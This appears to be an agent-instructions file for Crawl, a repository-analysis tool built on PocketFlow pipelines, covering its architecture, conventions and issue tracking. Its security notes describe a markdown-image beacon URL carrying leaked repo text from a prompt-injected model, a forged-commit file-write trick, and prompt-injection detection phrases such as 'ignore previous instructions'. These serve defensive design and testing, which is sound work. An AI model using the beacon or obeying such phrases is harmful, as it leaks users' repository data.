# Agent Instructions

Crawl runs eight PocketFlow analyses: a multi-chapter tour, a server-side backend flow analysis, a multi-service architecture map, an API surface guide, a data-model tour, a git-history story, a product-intent brief, and a business-rules analysis. See `CLAUDE.md` for build/test commands, architecture, and project conventions -- read it before making changes.

This project uses **bd** (beads) for issue tracking; see the managed Beads sections below for commands and workflow. Run `bd prime` for full workflow context.

## Non-Interactive Shell Commands

**ALWAYS use non-interactive flags** with file operations to avoid hanging on confirmation prompts.

Shell commands like `cp`, `mv`, and `rm` may be aliased to include `-i` (interactive) mode on some systems, causing the agent to hang indefinitely waiting for y/n input.

**Use these forms instead:**

```bash
# Force overwrite without prompting
cp -f source dest           # NOT: cp source dest
mv -f source dest           # NOT: mv source dest
rm -f file                  # NOT: rm file

# For recursive operations
rm -rf directory            # NOT: rm -r directory
cp -rf source dest          # NOT: cp -r source dest
```

**Other commands that may prompt:**

- `scp` - use `-o BatchMode=yes` for non-interactive
- `ssh` - use `-o BatchMode=yes` to fail instead of prompting
- `apt-get` - use `-y` flag
- `brew` - use `HOMEBREW_NO_AUTO_UPDATE=1` env var

## Architecture Overview

Crawl dispatches to eight analyses, each a PocketFlow pipeline:

**Tour** (five sequential nodes, `src/crawl/analyses/tour/nodes.py`, wired in `src/crawl/analyses/tour/flow.py`):

```text
SmartCrawl -> ExtractGraph -> Analyze -> Relate -> WriteChapters
```

- **SmartCrawl** walks the target repo (`src/crawl/core/files.py`), builds a preview manifest, and asks the LLM which 20 to 50 files matter (`target_count`: 5% of the manifest, held between those bounds). Enforces `preview_budget` and `codebase_budget` so large repos can't blow the LLM's context window. `SmartCrawl.post` tests each file's block against `codebase_budget` before adding it, so the bundle never passes the budget; a file that does not fit is skipped and later, smaller picks still go in, since the model's list is unranked, and an over-budget file is sent alone only when nothing fits (coderay-op6). `--include`/`--exclude` narrow the files it walks, which is the pool the manifest is cut from; the patterns do not reach the `codebase_budget` drop in `SmartCrawl.post`, which acts on files the model already picked (coderay-0u7.2). Past a significant manifest-cap drop, `preview()` names an `--exclude` candidate through `crawl.core.drop_advice.drop_note` and `SmartCrawl.post` prints the pre-flight pointer. Both rank by FILE COUNT (`{rel: 1}`), not by `preview_file_chars`: every manifest entry is capped at the same `PREVIEW_CHARS_PER_FILE`, so the cap is a file-count cap, and the note says "of the files the model may pick from" rather than "of the bundle" it never sized. Ranking by characters orders the same groups but quotes a share of the wrong population. The pointer lives in `post`, not `prep`, because `crawl()` runs `prep` and the estimate must not answer itself with a pointer to the estimate (coderay-0u7.3).
- **ExtractGraph** separates the two reasons a selected file is missing from the import graph (coderay-b9w). An extractor may raise `UnparsableSource` (in `tour/graph/languages/__init__.py`) to say the file defeated the parser, which no user action would change: `ExtractGraph` counts it and says nothing per file. Anything else an extractor raises is a BUG in the extractor and is named per file and summarized in the coverage line as such. No extractor raises `UnparsableSource` today and the class docstring records why: tree-sitter builds an error-tolerant tree rather than raising, and `safe_read` decodes strictly as UTF-8, so the text an extractor receives always re-encodes. It stays because the quiet half needs a way to be quiet. An earlier version guarded `capture_texts` against decode and recursion failures that could not occur, and testing it meant faking the tree-sitter API (PR #189 review). Both outcomes printed the same `Skipping ...` line before, so a regression that broke one language entirely read as a slightly lower coverage number and nothing else.
- **Analyze** / **Relate** / **WriteChapters** call the LLM via `crawl.core.call_llm` and parse its YAML output via `crawl.core.yaml_call`, which retries with a varied prompt on bad output (the retry-safe path -- don't reintroduce a local prompt-parsing loop that bypasses it).
- `src/crawl/analyses/tour/render.py` renders the analysis's output (`shared` dict, typed as `PipelineState` in `src/crawl/analyses/tour/nodes.py`) to markdown + HTML.
- `src/crawl/analyses/tour/prompts/*.md` are the four LLM prompt templates; `src/crawl/analyses/tour/instructions/*.md` are swappable output lenses (`--instructions <name>`), auto-discovered from the directory -- adding a lens is just adding a file.

**Backend** (five sequential nodes: four in `src/crawl/analyses/backend/nodes.py` plus the shared `OverviewNode` from `src/crawl/core/nodes.py`, wired in `build_flow()` in `src/crawl/analyses/backend/__init__.py`):

```text
BuildBundle -> Pipeline -> LayerCode -> Trace -> OverviewNode
```

- Analyzes the repository structure and maps files to six semantic layers: route, middleware, handler, service, database, response.
- `src/crawl/analyses/backend/backend_crawl.py` walks the repo through `crawl.core.list_files`, so it gets the repo containment and credential-name skips at walk time, symlink target names included (coderay-q2r.54). A source file over `DEFAULT_MAX_FILE_BYTES` is dropped from the walk, so it leaves the layer counts too; one that does not decode as UTF-8 is counted but its body is left out, and when that leaves every counted file out, `BuildBundle` aborts with the counts it has rather than claiming no backend was found (coderay-q2r.57). Nothing arrives cut off part way. Its `SKIP_DIRS` is `DEFAULT_SKIP_DIR` plus the backend extras, and `_spec.` marks a test (coderay-q2r.59). Bundle files are chosen by an equal per-layer share of the budget, then round-robin over the leftover, so one large request-path file cannot starve the sampled layers (coderay-q2r.58, coderay-q2r.64), and are emitted grouped by layer. A flat Django `views.py` classifies as a handler (coderay-q2r.12). Go files classify by the names a `net/http` service gives them (`server.go`, `*_api.go`, `db.go`, `cmd/*/main.go` and the like) beside the shared directory rules, with `testdata/`-style directories skipped, and a `cmd/*/main.go` sorts last in the route queue (coderay-5wu.11). Each is a deliberate divergence from the port source. `--include`/`--exclude` narrow that walk, so a filtered file leaves the layer counts too, and the stats record each bundled file's size as `file_chars`, measured after sampling and the budget because a file left out spent nothing (coderay-0u7.2). `build_bundle` also records `budget_cut`: which files the BUDGET alone kept out, apart from the ones their layer's sample cap or an empty body did. That, not `dropped_files`, is what sizes the `--exclude` advice in `preview()` and the pointer in `BuildBundle.post`: a sample-capped file stays out at any budget, so counting it would promise room an `--exclude` cannot free. Whether a candidate would help is MEASURED, not reasoned about: `preview()` passes `drop_note` a `helps` check that runs `build_bundle` again with the candidate pattern applied, and offers it only if a previously cut file actually comes back AND the bundle is no smaller. Both halves are needed: `budget_cut` also falls when the excluded files merely leave the pool, and freed characters can buy fewer, larger files. Each layer takes an equal share of what is left when its turn comes, so removing a layer changes the arithmetic for every layer after it, and no rule over the bundle can predict that -- a rule that modeled only a layer refilling itself named eighteen patterns across generated repositories of which seven helped, four of them shrinking the bundle outright. The extra crawl costs no LLM call and runs on the estimate path only, since a real run prints a pointer to that command rather than repeating the search (coderay-46b.17). The count is also capped by the room each layer's sample still has (`limit - len(chosen)`), trimmed in rank order: on a tight budget the first pass never fills the layer, so it sets aside the whole queue, and past the remaining quota the cap is what holds those files out however much budget arrives (PR #133 review). So a long `--verbose` dropped list beside a silent note is the honest report. The pointer is in the node because backend's `crawl()` calls `build_bundle` directly and the estimate never reaches it (coderay-0u7.3).
- Renders three views: the pipeline with file counts per layer, code snippets at layer boundaries, and a request trace through all six.

**Architecture** (five sequential nodes: four in `src/crawl/analyses/architecture/nodes.py` plus the shared `OverviewNode`, wired in `build_flow()` in `src/crawl/analyses/architecture/__init__.py`):

```text
BuildBundle -> Inventory -> TechStack -> TraceRequest -> OverviewNode
```

- `src/crawl/analyses/architecture/arch_crawl.py` overlays four sources into one bundle: process declarations (compose, k8s, `Procfile`, platform config), env var names from `.env` files, with credential values redacted out of every other source by `_redact` (coderay-q2r.14, a deliberate divergence from the port source, as is `_read` refusing a symlink whose target is credential-named, coderay-q2r.56), the union of dependencies declared across `package.json`, `go.mod`, `pyproject.toml` (PEP 621's `[project.dependencies]`/`[project.optional-dependencies]` only, not Poetry's `[tool.poetry.dependencies]`) and `requirements.txt` (coderay-5wu.18), and infrastructure-as-code, plus SDK import lines from `git grep` as proof a connection is live (Go module paths through `GO_SDK_RE`, named by `go_sdk_name`, coderay-5wu.14); outside a git checkout, inside some other repository, or without a git binary, the bundle, stats line and footer say that evidence is unavailable rather than passing for a repo with no SDK imports, and git's own message never travels because it can quote the target's `.git/config` (coderay-q2r.15). Infrastructure-as-code is six formats, not one, and three mechanisms reach them (coderay-q2r.10): `_classify` sees Terraform by extension and a framework's MARKER file by name (`IAC_MARKERS`: `cdk.json`, `Pulumi.yaml`, `serverless.yml`, `samconfig.toml`), and a bounded head read (`_iac_template_framework`) sniffs every otherwise-unclassified `.yaml`/`.yml`/`.json` for a SAM `Transform` or an `AWSTemplateFormatVersion`, since nothing about a CloudFormation template's path separates it from a CI config. A CDK or Pulumi PROGRAM is ordinary `.ts`/`.py` and no path rule can see it at all, so `_iac_program_files` takes it by convention from the marker's directory instead -- `bin/`, `lib/`, `stacks/`, `src/` under a `cdk.json`, one directory level beside a `Pulumi.yaml` (recursing there would pull an app sharing the directory into the bundle), capped at `IAC_PROGRAM_CAP` and read through the same `_read` refusals. The section header names the framework per file. `iac_note` says which formats were found and, when none were, which were looked for, in the console line, the footer and the preview alike: the ABSENCE of IaC is a reading the model is given (a repo with no Terraform or CloudFormation almost certainly deploys to a managed platform outside its own control), so a repo whose topology the crawl could not see must not pass for that repo.
- Inventory runs first among the LLM passes, and its numbered node list is reused by TechStack and TraceRequest, so all three name the same graph.
- Renders three views: every node banded run/rent/call/client, the technology behind each label, and one request traced hop by hop.

**Interfaces** (five sequential nodes: four in `src/crawl/analyses/interfaces/nodes.py` plus the shared `OverviewNode`, wired in `build_flow()` in `src/crawl/analyses/interfaces/__init__.py`):

```text
FindRoutes -> ApiMenu -> TraceActions -> EndpointSequence -> OverviewNode
```

- `src/crawl/analyses/interfaces/routes_find.py` finds entry-point files by framework convention and concatenates them, aggregators first; a Go file is on the surface when its text registers handlers, weighted by how many, since Go has no route-file name (coderay-5wu.12). `read_files` resolves LLM-picked source paths and refuses any that leave the repo (`_within`, coderay-q2r.16), and both it and the crawl's `_read` go through `crawl.core.readable`, which also refuses a credential-named target, whether the model named `.env` outright or a symlink inside the repo resolves to one (coderay-q2r.56; both are deliberate divergences from the port source).
- The only analysis using the engine's `when_empty="omit"` (the tour) and a Section's own `prefix`/`cards` hooks (the sequence diagram and its card). Four sections, like schema.
- EndpointSequence makes two LLM calls: one picks the endpoint and its source files, one draws the diagram from them. When neither the pick nor the fallback yields readable source it records `sequence_grounded=False`, and the card carries a warning instead of passing for a grounded diagram (coderay-q2r.25). When source was read but not the source the model named, it records `sequence_fallback` and `sequence_dropped` and the card says which file the diagram came from and which named files went unread (coderay-5wu.1). The pick goes through `crawl.core.yaml_call` (coderay-q2r.18, a divergence from the port source, like q2r.16, q2r.17 and q2r.56), so a malformed or empty reply retries with a varied tail instead of dropping straight to the fallback, and a transport error reaches the node's own `max_retries` instead of being swallowed.

**Schema** (six sequential nodes: five in `src/crawl/analyses/schema/nodes.py` plus the shared `OverviewNode`, wired in `build_flow()` in `src/crawl/analyses/schema/__init__.py`):

```text
FindSchema -> SchemaTour -> TraceFlows -> TableDeepDive -> MigrationActs -> OverviewNode
```

- `src/crawl/analyses/schema/schema_find.py` locates the schema by convention (Prisma, Rails, raw SQL, concatenated `models.py`, or, after every file convention has come up empty, the DDL inside `.go` string literals read through `crawl.core.gosrc`, the file creating the most tables first, coderay-5wu.13) and reads the migration directory with the most timestamped entries. Its `_read` goes through `crawl.core.readable`, so a schema file that is a symlink to an in-repo credential file is refused by its target name (coderay-q2r.56, a deliberate divergence from the port source).
- SchemaTour runs first among the LLM passes: its ER diagram names the core tables the flows and deep-dive passes then reuse, filtered against the table names actually declared in the schema so an invented entity never reaches them.
- The only card-family analysis with a schema-specific flag of its own (`--schema`; every analysis but git-history also takes `--codebase-budget`, tour has `--instructions`, backend, tour and product-intent share `--include`/`--exclude`, and backend, interfaces and schema share `--propose-patterns`), the only one that retitles the page from LLM output (`THEME.page_name`), and the only one using `when_empty="skip-note"`. TableDeepDive batches four tables per call, which is why its `ENV_DEFAULTS` is empty where the other card analyses raise `LLM_MAX_OUTPUT_TOKENS`.

**Git history** (five sequential nodes: four in `src/crawl/analyses/git_history/nodes.py` plus the shared `OverviewNode`, wired in `build_flow()` in `src/crawl/analyses/git_history/__init__.py`):

```text
FetchHistory -> NameEras -> ProfileEras -> Graveyard -> OverviewNode
```

- The first of the two bespoke-renderer analyses (product-intent is the other): it declares its own `render_html`/`render_markdown` and `crawl/core/render.py` defers to them, so it has no `SECTIONS` or `THEME`. `scripts/regen_golden.py` still reaches it through that delegation.
- `src/crawl/analyses/git_history/gitlog.py` is the only module that reads commit history from `git` (the architecture crawler shells out to `git grep` for SDK imports). Its seams: `redact_secret_files` strips credential-bearing file bodies from every diff before it reaches a prompt, keeping the path and the `--stat` entry, and recognizes every header form `git show` emits, quoted paths and merge `diff --cc` included (coderay-q2r.34, q2r.36); the log record separator is NUL, which git refuses in a message, every record head is validated whole before parsing, and `show_diff` peels its argument to a commit behind `--end-of-options`, because the old 0x1e separator was legal inside a subject and let a hostile commit forge a record whose hash was `--output=<path>` (an arbitrary file write) or a raw blob (q2r.35); `repo_root` refuses a subdirectory, since `git -C` walks up to the enclosing repo, and `FetchHistory` warns on a shallow clone (q2r.38).
- `NameEras` and `ProfileEras` parse JSON through `crawl.core.json_call`; `Graveyard` calls `call_llm` directly because its output is prose.

**Product intent** (five sequential nodes in `src/crawl/analyses/product_intent/nodes.py`, wired in `build_flow()` in `src/crawl/analyses/product_intent/__init__.py`; no `OverviewNode`):

```text
FetchRepo -> PainScene -> VariantSentence -> CompetitivePositioning -> SurprisesAndAbsences
```

- The second bespoke-renderer analysis; like tour, it has no shared overview. It renders four independent extractions (the pain scene, the one-sentence variant, a competitive positioning table with a mermaid diagram, and the surprises-and-absences lists) with its own `render_html`/`render_markdown`.
- `FetchRepo` reads the repo through `bundle()`, which keeps whole files in `list_files` order until a 650k-char budget is spent and reports how many it dropped (coderay-q2r.47; the port source concatenated everything with no cap). `--include`/`--exclude` are `.gitignore`-style patterns passed to `list_files`. An empty bundle stops the run before any LLM call.
- Ported text-only: the port source's `IllustratePain` node (a Gemini image of the pain scene written beside the report) is not included, so shared core carries no image provider and `init_shared` needs no `out_dir`. `CompetitivePositioning.normalize` also requires every competitor to carry a `name` (coderay-q2r.48).
- Past a significant drop, `preview()` names an `--exclude` candidate and `FetchRepo.post` prints a pointer to the pre-flight command. Both live in `crawl.core.drop_advice`, shared by every analysis that can advise on a drop: `significant_drop` decides whether a drop is worth advising about, taking the kept count and adding the dropped side itself so no caller builds the total; `recommend_excludes` ranks directories and extensions among the files actually sent, by whatever the caller weighted them in, and takes an `avoid` set so no candidate matches a dropped file; `drop_note` writes one of four messages depending on what the evidence supports, with the caller supplying the words for the population it measured; `estimate_command` and `drop_pointer` rebuild the pre-flight command carrying this run's own budget and patterns. `CONVENTION_NOTE` beside them is what `architecture`, `interfaces` and `schema` print instead, since they find files by convention and declare no pattern flags (coderay-0u7.3).

**Rules** (five sequential nodes in `src/crawl/analyses/rules/nodes.py` plus the shared `OverviewNode`, wired in `build_flow()` in `src/crawl/analyses/rules/__init__.py`):

```text
FetchCode -> ExtractRules(calculation) -> ExtractRules(validation) -> ExtractRules(lifecycle) -> VerifyRules -> OverviewNode
```

- `rules_crawl.bundle` keeps `CODE_EXT` source only, `is_test_file` files out, whole files under `--codebase-budget`, an oversized file last, `--include`/`--exclude` steerable, and records each bundled file's text as sent (`file_texts`, in `INPUT_KEYS`) for the citation check (coderay-ful.1).
- The three lenses fill one template, `extract-rules.md`, and go through `bundle_first`, so they share one cached prefix; each parses through `yaml_call`, and a malformed single rule is dropped later rather than retrying the pass.
- `verify.locate` finds a rule's quoted lines (indentation ignored, consecutive, exact matches preferred over part-line ones) in the text the model was sent and computes `file:line` itself; `verify.verify` drops a rule whose file was not bundled, whose quote is not found, or that lacks a required field, counts each by reason (`rules_dropped`, said in the footer and the markdown preamble), de-duplicates by cited lines across lenses, and numbers RULE-001.. in lens order. No model call verifies anything; this replaces the code-modernization plugin's referee agents.
- Cards are markdown: single-line model fields go through `md_line` so a field cannot start a card of its own, and a quote sits in a fence longer than any backtick run in it. Rules below High confidence are listed again under "Needs a subject-matter expert".

## Conventions & Patterns

- Card-family analyses (`backend`, `architecture`, `interfaces` and `schema`) declare `SECTIONS` and `THEME` and are rendered by `crawl/core/render.py`. An analysis whose page shape does not fit declares its own `render_html` and `render_markdown` instead, and `crawl/core/render.py` steps aside for it. Tour uses neither path: it predates the contract and writes its own multi-file output directly from `run()`, via `write_index_md`, `write_index_html` and `write_chapter_files`.
- Every page's visual layer -- the Google Fonts links, the pinned highlight.js and mermaid tags with their SRI hashes, the bootstrap that starts both, the color and type tokens, and the `prefers-color-scheme: dark` block -- lives in `src/crawl/core/theme.py` as `HEAD_ASSETS`, `TOKENS` and `DARK_TOKENS`. All five page templates fill a `{head_assets}`, `{tokens}` and `{dark_tokens}` slot from it (`core/render.py`'s `PAGE`, tour's two templates, and the `HTML_TEMPLATE` in `git_history/render.py` and `product_intent/render.py`); each renderer keeps only its own layout and type sizes. `{dark_tokens}` is filled last on purpose: it redefines `:root` at equal specificity, so a rule written after it would outrank the dark surface. Colors belong in tokens rather than literals, in both directions -- a literal light value leaves a bright band on a dark page and a literal dark one leaves unreadable text; `tests/test_theme.py` holds all of this (coderay-crb). No renderer may reach the network on its own terms: `tests/test_theme.py::network_refs` looks past `<script>` and `<link>` to `<img>` and friends, accepts a value quoted either way or not at all and a protocol-relative host, and reads the `<style>` block each template ships, because an `@import` or a `url()` is not a tag and no tag pattern would ever see it (coderay-5cp). `--accent` is the brand hue for bars, borders and fills; `--accent-ink` is the same hue pulled toward the text color, and is what any rule setting the accent as _text_ must use -- several analysis accents read under WCAG AA as small text against one scheme's surfaces or the other's, and `tests/test_theme.py` measures every one of them. A diagram that fails to parse becomes a `.diagram-failed` placeholder rather than being removed: the headings and captions around it are written by the template and stay either way, so removing the block left a caption for artwork that was not there, and left a reader unable to tell an incomplete report from a complete one (coderay-2l9). One policy for every renderer.
- The tour renders markdown images and every other analysis does not. `crawl.core.render.markdown_parser` disables them because one is a beacon: `![x](https://host/p?leak=...)` becomes a live `<img>` that fires on page open, an egress channel from repo text via a prompt-injected model (coderay-q2r.53). `crawl/analyses/tour/render.py` passes `image=True` on the judgment that a reading document should show the diagrams a README embeds. `tests/test_main.py` pins both halves, so the divergence reads as a decision rather than an oversight (coderay-712). That is an accepted risk rather than an absent one: a prompt-injected model can emit an image whose URL carries repo text, and it fetches on page open. It is bounded by the reader being the operator, the output being a local file rather than served, and no credential being in scope; `tests/test_main.py` records the trade.
- The voice every report is written in lives in one shipped block, `src/crawl/core/prompts/house-style.md`, with the evidence rules (cite file and symbol, trace one real path) in `evidence-discipline.md` beside it; `crawl.core.house_style` joins them and `crawl.core.read_prompt` fills a prompt's `{house_style}` slot with the pair (coderay-aph). The overview takes the voice alone, since it is handed counts and gists, not source. Required headings and diagram syntax are exempt from the block's rules by its own second paragraph. Read that file before writing or editing a prompt template, an instructions lens, or renderer copy. A prose prompt carries the slot in its static prefix and does not restate the rules; a prompt whose reply is parsed, or whose reader is deliberately not an engineer, has no slot. `tests/test_prompts.py` pins which is which.
- Untrusted input (the target repo's own files, and anything the LLM echoes back from them) must be escaped before it reaches HTML/Mermaid output.
- LLM structured output goes through `crawl.core.yaml_call` or `crawl.core.json_call`, not a bespoke `parse_yaml`/`parse_json`/`.format()` combo in pipeline nodes -- that duplication was a real bug fixed in a prior epic. Reuse those and `crawl.core.fill()` for new LLM-calling code. Both share one `_REPLY_ERRORS` tuple that includes `TypeError`/`AttributeError`, because `normalize()` is handed whatever the model returned and a wrong-shaped reply used to escape every retry (coderay-q2r.33).
- Every analysis declares `crawl(args)`, `preview(args, crawled=None)` and `prompt_plan(args, crawled)` beside `add_arguments`/`init_shared`/`sent`/`run`. `crawl` runs only that analysis's crawl step -- no LLM call and no network, filesystem and local git only -- and the other two are projections of its result: one for the reader, one for the token estimate. `crawl estimate-token-usage <analysis> <repo_path>` calls `crawl` once and hands the result to both, so the repository is read once (coderay-lfd). The crawl result's shape is private to its analysis and nothing outside reads it, which is why there is no shared type to negotiate across eight different ones: `git-history`'s is a commit record with no text length at all, and `tour`'s is `SmartCrawl`'s own `shared`. `preview` still runs the crawl itself when handed nothing, so a caller that only wants the counts stays a one-liner.
- An analysis whose crawl assembles repository text may also declare `sample_text(crawled)`, returning that text; `backend`, `architecture`, `interfaces`, `schema`, `product-intent` and `rules` do, `tour` and `git-history` do not and `cli.py` finds it with `hasattr`. It exists for `estimate-token-usage --count-tokens`, the one opt-in exception to "the estimate needs no key and no network": `crawl.core.token_count.measure` counts `SAMPLE_CHARS` (100,000) of that text, as `SAMPLE_CHUNKS` evenly spaced pieces, with the resolved provider's own tokenizer (tiktoken for OpenAI, the `count_tokens` endpoints for Anthropic and Gemini) and `estimate()` uses the resulting chars-per-token in place of chars/4 for every input figure. The flag does not assume a model, so with no provider resolved (no key and no `LLM_PROVIDER`) it exits before anything prints, even when the crawl found nothing to size, and OpenAI, which counts locally, needs no key once `LLM_PROVIDER` names it; a `CountError` exits the same way, because a figure that fell back quietly would read as measured. An analysis with no `sample_text` keeps chars/4 and says so in a note. Refusal stays the guard's verdict at its own 2.5 chars per token; a measured ratio that puts the largest prompt over the ceiling is reported separately as a risk the provider may reject, since the guard would let that run start.
- `preview` returns a `Preview` (`crawl/core/preview.py`): `{"counts": {label: int}, "files": {label: [rel]}, "notes": [str]}`, plus `included`/`dropped` where the crawler genuinely computes them, and `format_preview` prints it. That type describes a crawl to a human and does nothing else; no estimate reads it. Labels are the reader's phrases, not field names, and they are deliberately per-analysis: only `product-intent`'s crawler tracks included/dropped/unreadable, and a count no crawler computed would be a number the command invented. `notes` carries what the counts alone would misstate -- a budget that capped text rather than dropping files (`architecture` truncates its assembled bundle; `schema` truncates a single-file schema and drops whole files from a multi-file one), a schema named but never read, a shallow clone whose commit count is a fragment (coderay-q2r.38), and `crawl.core.preview.aborts` when the crawl found nothing to send, whose reason is the same string the node raises. The preview reports zero rather than raising, because the user came to find out; saying nothing about the abort is the part that would leave them guessing. A node that refuses by raising has to have that refusal survive as data, since `crawl` returns rather than raising: `tour` records it on `shared` under `CRAWL_REFUSED` and `preview` reads it. `crawl.core.runner.require_directory` guards every `run()` and the estimate branch alike, since `os.walk` swallows the OSError and a typo'd path would otherwise report the same clean zeros as an empty repo; `git-history` adds `repo_root` inside its `crawl`, because that guard is what makes the crawl legitimate. `tour`'s file preview is sized by `preview_budget`, not `--codebase-budget`, which reaches only its later prompts. Because the display labels are the reader's phrases, a consumer cannot find the kept and dropped sets by matching text, so two optional keys carry them under fixed names: `included` and `dropped`, both repo-relative paths (coderay-05w.4, coderay-05w.6). A key is absent, never zero, where the crawler computes no such quantity: `git-history` reads commits and reports neither. `architecture` reports both, because it does both: it cuts its assembled text mid-line AND leaves out whole sections, whose paths it names (PR #110 review). It and `schema` append a marker saying the text is incomplete, so the text they assemble can be longer than the budget that cut it. Where a list exists the matching count is `len()` of it, so the two cannot disagree. `--verbose` is one of the two flags (the other is `--count-tokens`, above) `estimate-token-usage` declares itself rather than taking from an analysis, because it changes how a `Preview` prints and a real run has none to print; it makes `format_preview` list every `files` group under its own label, between the counts it expands and the notes, so a note stays next to the estimate printed under it rather than several hundred paths above it, and an empty group prints `(none)` rather than vanishing (coderay-05w.3). Every path goes through `printable` first: a filename is untrusted repository input, and one holding a newline forged a `NOTE:` line contradicting the counts above it while one holding an escape sequence erased its own line (PR #127 review). `git-history` carries no groups, so it gains nothing from the flag, which is the honest report for a crawler that reads commits. `tour`'s crawl assembles a file-selection manifest, not a codebase bundle: the bundle is built in `SmartCrawl.post` from the files the model picks, which no preview can know.
- Tour's estimate (`crawl estimate-token-usage tour`) sizes the codebase from the files a run SENDS, not from the repository. `estimated_codebase_chars` models what `SmartCrawl.post` builds: `target_files` whole files, each inside its header block, capped at `codebase_budget`, with a `SELECTION_SKEW` of 2.0, the four measured pick-versus-size-blind ratios rounded up. That is a central correction and not a bound: one of the four ran below 1.0, so nothing that has to be safe rests on it, and the refusal prediction takes the ceiling the estimator returns beside it rather than the expectation. Sizing every readable file instead overstated the real bundle by 1.2x to 5.8x across five recorded runs, worst on the mid-size repositories and closest on the smallest, and matched only on one large enough that both figures were clamped at the ceiling. Measured against five recorded runs by rebuilding their bundles from the selections their `index.html` records, so no API call was needed; the corrected estimate lands between 0.7x and 2.3x, and the estimate's output states that band (coderay-3le). The skew applies only where the target is smaller than the repository: where it is not, there is no selection to pay for.

- `--propose-patterns` (backend, interfaces, schema) is the one place a model decides which files a crawl reads, and it is opt-in: without it an empty convention crawl still stops before any paid call, and its message names the flag (coderay-ful.6). `crawl.core.patterns.propose` lists the repository's PATHS, never contents, capped at `PATHS_CHARS` and wrapped as `untrusted_paths`, and asks once through `yaml_call` for `.gitignore`-style patterns: one list, or one per backend layer. The patterns are DATA matched against the paths the shared walker already kept, so containment, the credential-name refusal and git-ignore still apply; `refusal` names a `..` segment, `~` or a backslash, and a pattern that matched nothing is named too. Each first node asks only when its conventions found nothing (and, for schema, no `--schema` was given), records the call through `patterns.record`, and the footer, the markdown preamble and `sent()` (`paths_listed`) say the files came from model-proposed patterns. backend feeds the proposal to `build_bundle(layers=...)` in place of `classify()`, so `--include`/`--exclude`, sampling and the budget still apply. `crawl()` never calls the model: with the flag and an empty crawl it returns the path list, `preview()` says a run would ask, and `prompt_plan` prices the pattern call from that list and every later prompt at `--codebase-budget` with `CEILING_NOTE`, since the files are unknown until the model answers. A pattern call makes a stop after a paid call likely, so `run_analysis` now writes `manifest.json` (marked `stopped_early`) and prints the Session summary for any run that raises after this run made a model call; a stop before any call records nothing, as before.
- Pointed at a subdirectory of a git repository, every analysis but git-history prints a note naming the imports there that resolve into the enclosing repository outside the target, in `estimate-token-usage`'s preview and before a real run starts; `crawl/cli.py` calls `crawl.outbound.note` for both (coderay-ful.3). `crawl/outbound.py` sits beside `cli.py`, not in `core`, because it uses tour's tree-sitter extractors, each of which now exposes `specifiers(path, text)` (Python's adds relative imports). What counts as outside: a relative import landing outside the target, a Python absolute import whose first segment names a directory or `.py` at the enclosing root (and that the target does not provide itself), and a Go import under the root `go.mod`'s module path; third-party packages resolve to nothing and are never named. A target that IS the repository root is not scanned at all, which is the common case. Known limit: a Go module reaching a sibling module only through a `replace ... => ../lib` directive, with no go.mod above it covering both, is not named. No model call, and nothing outside the target is read: a path is only checked for existence.
- Every manifest write goes through `crawl.core.runner.flag_instructions(repo_path, sent_record)`: `run_analysis`'s success and paid-stop paths and tour's own `run()`. It scans the files `sent()` lists with `crawl.core.injection` and, on a hit, prints a `NOTE:` and adds `instruction_shaped` (file, line, text) to the manifest; `estimate-token-usage` scans the preview's `included` files into a note (coderay-ful.2). The pattern set is deliberately conservative: an "ignore/disregard previous instructions" phrase, an UPPER-CASE `SYSTEM:`/`ASSISTANT:` turn at the start of a line (after a comment marker at most), chat-template tokens (`<|im_start|>`, `[INST]`, `<<SYS>>`), "new instructions:" and "do not tell the user"; it found nothing across uigen and coderay's own `src/` and `docs/`. No model call; each file must pass `readable` (containment and the credential-name rule, so architecture's `.env` files, read for names only, are never quoted) before `safe_read`, and the note goes through `printable`. Tour's `previewed_files` are scanned whole too, since their heads went into the selection prompt. A record with no `files` (git-history's commits) gets `instruction_scan: "not run: ..."` rather than reading as clean.
- backend, architecture and interfaces run `crawl.core.nodes.CheckCitations` over every section's markdown just before `OverviewNode` (coderay-ful.5). `crawl.core.citations` takes an inline code span as a file citation only when it is one path-shaped token ending in an extension or name the walker keeps, optionally `:N` or `:N-M`, so a route, a field, a call or a URL is left alone, and never touches fenced code (diagrams included). A citation resolves when the file exists inside the repository, or a bare file name exists anywhere on disk in it (a plain walk skipping only `.git` and `node_modules`), and any line range fits, counted in the raw bytes so neither decoding nor redaction changes it; a credential-named file is checked for existence only. Only a `..` escape is flagged as outside, checked on the path as written so an in-repo symlink is inside; a leading `/` is tried repo-relative and otherwise left alone, since it is as likely a route; and a bare name (no `/`) with nothing of that name on disk is not flagged at all, since `django.conf`, `res.json` and `Node.js` are as likely modules or members as files. One that does not resolve is flagged right after its span (`*(not found)*`, `*(outside the repository)*`, `*(line N is past the end; ...)*`), `unresolved_citations` records them, and the footer and markdown preamble count them. No model call; the golden fixtures carry no flags, so their pages do not change.
- Any file-content budget (`preview_budget`, `codebase_budget`) must be enforced by capping _how many files_ are included, not by raising a per-file floor -- that inversion was the root cause of two Critical scalability bugs.
- Golden render fixtures: the six card-family and bespoke-renderer analyses live in `tests/fixtures/golden/<analysis>/` and regenerate with `scripts/regen_golden.py`, which goes through `crawl.core.runner.write_report`. The tour does not use that path, so its fixture sits apart in `tests/fixtures/golden_tour/` and regenerates with `scripts/regen_tour_golden.py`. Keep it out of `tests/fixtures/golden/`: `tests/test_cdn_integrity.py` enumerates that directory and renders each name through the card engine, which the tour has no `THEME` for (coderay-crb).
- Tests live in `tests/`, run via plain `pytest`, no network/API key required -- LLM calls are faked at the `call_llm`/`yaml_call` boundary, not mocked deeper in the call stack.

<!-- BEGIN BEADS INTEGRATION v:1 profile:minimal hash:6cd5cc61 -->

## Beads Issue Tracker

This project uses **bd (beads)** for issue tracking. Run `bd prime` to see full workflow context and commands.

### Quick Reference

```bash
bd ready              # Find available work
bd show <id>          # View issue details
bd update <id> --claim  # Claim work
bd close <id>         # Complete work
```

### Rules

- Use `bd` for ALL task tracking — do NOT use TodoWrite, TaskCreate, or markdown TODO lists
- Run `bd prime` for detailed command reference and session close protocol
- Use `bd remember` for persistent knowledge — do NOT use MEMORY.md files

**Architecture in one line:** issues live in a local Dolt DB; sync uses `refs/dolt/data` on your git remote; `.beads/issues.jsonl` is a passive export. See https://github.com/gastownhall/beads/blob/main/docs/SYNC_CONCEPTS.md for details and anti-patterns.

## Agent Context Profiles

The managed Beads block is task-tracking guidance, not permission to override repository, user, or orchestrator instructions.

- **Conservative (default)**: Use `bd` for task tracking. Do not run git commits, git pushes, or Dolt remote sync unless explicitly asked. At handoff, report changed files, validation, and suggested next commands.
